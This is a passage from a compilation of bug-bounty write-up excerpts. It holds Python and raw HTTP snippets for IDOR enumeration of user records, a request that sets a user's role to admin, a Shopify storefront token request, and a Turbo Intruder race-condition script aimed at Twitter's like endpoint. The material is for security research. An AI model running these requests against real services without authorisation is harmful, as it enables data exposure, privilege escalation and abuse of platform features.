    r = requests.get(f"https://api.appsecwarrior.com/user/{id}")  
    if r.status_code == 200:  # If accessible
        print(f"ID {id} is accessible! Data: {r.text[:50]}...")
```

## 40. Bug Bounty Tips
- Source: `telegram writeups (verbatim excerpts)`

```
data = {"user_id": id, "role": "admin"}
r = requests.post("https://api.appsecwarrior.com/update_role", json=data)
if "success" in r.text:
    print(f"Role changed for ID {id}!")
```

## 41. Bug Bounty Tips
- Source: `telegram writeups (verbatim excerpts)`

```
headers = {"Authorization": "Bearer YOUR_TOKEN"}
r = requests.get(f"https://api.appsecwarrior.com/user/{id}", headers=headers)
```

## 42. Environment Cross-Trust
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/2025–01/graphql.json HTTP/2 
Host: redacted-dev.myshopify.com 
X-Shopify-Storefront-Access-Token: token_value 
Content-Type: application/json 
{"query":"{ shop { name } }"}
```

## 43. Hacking the Like Functionality of Twitter!
- Source: `telegram writeups (verbatim excerpts)`

```
POST /i/api/graphql/lI07N6Otwv1PhnEgXILM7A/FavoriteTweet HTTP/2
Host: twitter.com
Cookie: guest_id_marketing=REDACTED; 
guest_id_ads=REDACTED; 
personalization_id="REDACTED"; 
guest_id=REDACTED; 
ct0=REDACTED; 
_ga=REDACTED; 
kdt=REDACTED; 
twid=REDACTED; auth_token=REDACTED; dnt=1; external_referer=REDACTED;
 _gid=REDACTED; lang=en
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/111.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 83
Referer: https://twitter.com/home
X-Twitter-Auth-Type: OAuth2Session
X-Csrf-Token: REDACTED
X-Twitter-Client-Language: en
X-Twitter-Active-User: yes
Origin: https://twitter.com
Dnt: 1
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Sec-Gpc: 1
Authorization: Bearer REDACTED
Te: trailers
{"variables":{"tweet_id":"REDACTED"},"queryId":"REDACTED"}
```

## 44. Hacking the Like Functionality of Twitter!
- Source: `telegram writeups (verbatim excerpts)`

```
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=False
                           )
    # the 'gate' argument blocks the final byte of each request until openGate is invoked
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    # wait until every 'race1' tagged request is ready
    # then send the final byte of each request
    # (this method is non-blocking, just like queue)
    engine.openGate('race1')
    engine.complete(timeout=60)
def handleResponse(req, interesting):
    table.add(req)
```
